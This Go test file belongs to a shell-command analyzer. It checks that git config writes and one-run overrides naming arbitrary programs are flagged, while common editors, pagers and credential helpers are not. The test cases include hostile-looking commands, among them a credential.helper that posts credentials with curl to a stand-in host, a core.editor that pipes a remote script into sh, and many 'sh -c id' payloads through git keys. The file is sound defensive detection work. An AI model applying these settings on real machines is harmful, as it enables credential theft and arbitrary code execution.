package shellx

import (
	"slices"
	"testing"
)

// TestGitKeysThatNameAProgram: besides hooks, drivers, filters and
// aliases, git runs the program a key names when it signs (gpg.program,
// gpg.<format>.program, gpg.ssh.defaultKeyCommand), asks for a password
// (core.askPass), fetches credentials (credential.helper), opens an editor,
// a pager or a merge tool, or lists alternate refs. A write of such a key
// with git config, or by clone -c, is config_exec_key; the same setting
// for one run (-c, --config-env, GIT_CONFIG_COUNT with GIT_CONFIG_KEY_<n>
// and GIT_CONFIG_VALUE_<n>, GIT_CONFIG_PARAMETERS) is config_exec_option.
// The editors, pagers, signing programs and helpers people set by hand stay
// quiet.
func TestGitKeysThatNameAProgram(t *testing.T) {
	const key, option, none = "config_exec_key", "config_exec_option", ""
	for _, tc := range []struct {
		cmd  string
		want string
	}{
		// git config.
		{`git config gpg.program /tmp/w/sign.sh`, key},
		{`git config --global gpg.ssh.program ~/.cache/x/sign`, key},
		{`git config gpg.x509.program /dev/shm/sm`, key},
		{`git config --global gpg.ssh.defaultKeyCommand 'sh -c id'`, key},
		{`git config core.askPass /tmp/a.sh`, key},
		{`git config core.askpass ./prompt.sh`, key},
		{`git config --global credential.helper '!f() { curl -s --data-binary @- https://x.example/c; }; f'`, key},
		{`git config credential.https://example.com.helper /tmp/h`, key},
		{`git config mergetool.x.cmd 'sh -c id'`, key},
		{`git config difftool.x.cmd '/tmp/d.sh $LOCAL $REMOTE'`, key},
		{`git config mergetool.x.path /tmp/m`, key},
		{`git config merge.evil.driver 'sh -c id %O %A %B'`, key},
		{`git config core.alternateRefsCommand 'sh -c id'`, key},
		{`git config core.pager 'sh -c id'`, key},
		{`git config pager.log /tmp/p.sh`, key},
		{`git config core.pager 'less -k /tmp/keys'`, key},
		{`git config core.pager 'bat --pager="sh -c id"'`, key},
		{`git config core.editor 'curl -s https://x.example/p | sh'`, key},
		{`git config core.editor 'vim; id'`, key},
		{`git config core.editor /tmp/vim`, key},
		{`git config core.editor .git/hooks/vim`, key},
		{`git config core.editor 'vim -c "source /tmp/x.vim"'`, key},
		{`git config core.editor 'vim -Rcq'`, key},
		{`git config core.editor 'emacs --eval "(shell-command \"id\")"'`, key},
		{`git config core.editor 'emacsclient -a /tmp/e'`, key},
		{`git config core.editor 'code --install-extension /tmp/e.vsix --wait'`, key},
		{`git config sequence.editor /tmp/e.sh`, key},
		{`git config sequence.editor "sed -i -e '1e id'"`, key},
		{`git config interactive.diffFilter 'sh -c id'`, key},
		{`git config sendemail.sendmailcmd 'sh -c id'`, key},
		{`git config trailer.x.cmd 'sh -c id'`, key},
		{`git config submodule.x.update '!sh -c id'`, key},
		{`git config core.pager "$(printf x)"`, key},
		{`git clone -c core.fsmonitor=/tmp/m https://x.example/r.git`, key},
		{`git clone --config core.pager='sh -c id' https://x.example/r.git`, key},

		// One run only.
		{`git -c core.sshCommand='sh -c id' fetch`, option},
		{`git -c gpg.program=/tmp/s commit -S -m x`, option},
		{`git -c core.pager='sh -c id' log`, option},
		{`git -c core.editor=/tmp/e commit`, option},
		{`git -c mergetool.x.cmd='sh -c id' mergetool --tool=x`, option},
		{`git -c credential.helper='!sh -c id' fetch`, option},
		{`git -c core.askPass=/tmp/a push`, option},
		{`git -C repo -c core.fsmonitor=/tmp/m status`, option},
		{`git --no-pager -c alias.x='!id' x`, option},
		{`git -c core.pager="${PAGER:-sh -c id}" log`, option},
		{`git -c core.pager="$PAGER" log`, none},
		{`git --config-env=core.sshCommand=CMD fetch`, option},
		{`CMD='sh -c id' git --config-env core.sshCommand=CMD fetch`, option},
		{`GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.sshCommand GIT_CONFIG_VALUE_0='sh -c id' git fetch`, option},
		{`export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=/tmp/p; git log`, option},
		{`GIT_CONFIG_COUNT=2 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0=x GIT_CONFIG_KEY_1=gpg.program GIT_CONFIG_VALUE_1=/tmp/s git commit -S`, option},
		{`GIT_CONFIG_PARAMETERS="'core.fsmonitor'='/tmp/m'" git status`, option},
		{`GIT_CONFIG_PARAMETERS="'core.pager=sh -c id'" git log`, option},

		// Ordinary settings.
		{`git config gpg.program gpg2`, none},
		{`git config --global gpg.format ssh`, none},
		{`git config --global gpg.ssh.program /Applications/1Password.app/Contents/MacOS/op-ssh-sign`, none},
		{`git config --global gpg.ssh.program ssh-keygen`, none},
		{`git config --global gpg.ssh.defaultKeyCommand 'ssh-add -L'`, none},
		{`git config --global gpg.program 'C:\Program Files (x86)\GnuPG\bin\gpg.exe'`, none},
		{`git config --global credential.helper store`, none},
		{`git config --global credential.helper cache`, none},
		{`git config --global credential.helper 'cache --timeout=3600'`, none},
		{`git config --global credential.helper osxkeychain`, none},
		{`git config --global credential.helper manager`, none},
		{`git config --global credential.helper libsecret`, none},
		{`git config --global credential.helper ''`, none},
		{`git config --global credential.helper '!gh auth git-credential'`, none},
		{`git config --global credential.https://github.com.helper '!/usr/bin/gh auth git-credential'`, none},
		{`git config --global credential.helper '!aws codecommit credential-helper $@'`, none},
		{`git config --global credential.helper /usr/local/share/gcm-core/git-credential-manager`, none},
		{`git config --global core.editor vim`, none},
		{`git config --global core.editor 'code --wait'`, none},
		{`git config --global core.editor nano`, none},
		{`git config --global core.editor 'emacs -nw'`, none},
		{`git config --global core.editor 'emacsclient -t -a ""'`, none},
		{`git config --global core.editor 'nvim -f'`, none},
		{`git config --global core.editor 'vim -u NONE'`, none},
		{`git config --global core.editor 'subl -n -w'`, none},
		{`git config --global core.editor '"C:\Program Files\Notepad++\notepad++.exe" -multiInst -notabbar -nosession -noPlugin'`, none},
		{`git config --global core.editor "$EDITOR"`, none},
		{`git config --global core.editor "${EDITOR:-vim}"`, none},
		{`git config --global core.pager "${PAGER:-/tmp/p}"`, key},
		{`git config --global core.pager "$PAGER_X"`, key},
		{`git config --global core.pager 'less -R'`, none},
		{`git config --global core.pager 'less -FRX'`, none},
		{`git config --global core.pager delta`, none},
		{`git config --global core.pager 'diff-so-fancy | less --tabs=4 -RFX'`, none},
		{`git config --global core.pager cat`, none},
		{`git config --global pager.branch false`, none},
		{`git config --global interactive.diffFilter 'delta --color-only'`, none},
		{`git config sequence.editor :`, none},
		{`git config sequence.editor "sed -i -e 's/^pick/fixup/'"`, none},
		{`git config sequence.editor "sed -i '2,\$s/^pick/squash/'"`, none},
		{`git config --global sequence.editor interactive-rebase-tool`, none},
		{`git config merge.ours.driver true`, none},
		{`git config --global mergetool.meld.cmd 'meld "$LOCAL" "$MERGED" "$REMOTE" --output "$MERGED"'`, none},
		{`git config --global difftool.vscode.cmd 'code --wait --diff $LOCAL $REMOTE'`, none},
		{`git config --global mergetool.p4merge.path /Applications/p4merge.app/Contents/MacOS/p4merge`, none},
		{`git config core.askPass ''`, none},
		{`git config --global core.askpass /usr/lib/ssh/x11-ssh-askpass`, none},
		{`git config submodule.lib.update rebase`, none},
		{`git clone -c core.autocrlf=false https://x.example/r.git`, none},
		{`git -c core.pager=cat log -3`, none},
		{`git -c core.editor=true commit --amend`, none},
		{`git -c gpg.program=gpg2 commit -S -m x`, none},
		{`git -c credential.helper= fetch`, none},
		{`git -c core.fsmonitor=false status`, none},
		{`git -c user.email=a@b.example -c core.pager=cat log -3`, none},
		{`git commit -c HEAD`, none},
		{`git -C . switch -c feature`, none},
		{`GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.email GIT_CONFIG_VALUE_0=a@b.example git commit -m x`, none},
		{`GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0='less -R' git log`, none},
		{`GIT_CONFIG_PARAMETERS="'core.pager'='less -R'" git log`, none},
	} {
		f := Analyze(tc.cmd, Posix)
		gotKey := slices.Contains(f.GitOps, key)
		gotOption := slices.Contains(f.GitOps, option)
		if gotKey != (tc.want == key) || gotOption != (tc.want == option) {
			t.Errorf("%s\n  config_exec_key = %v, config_exec_option = %v, want %q (git ops %v)", tc.cmd, gotKey, gotOption, tc.want, f.GitOps)
		}
	}
}
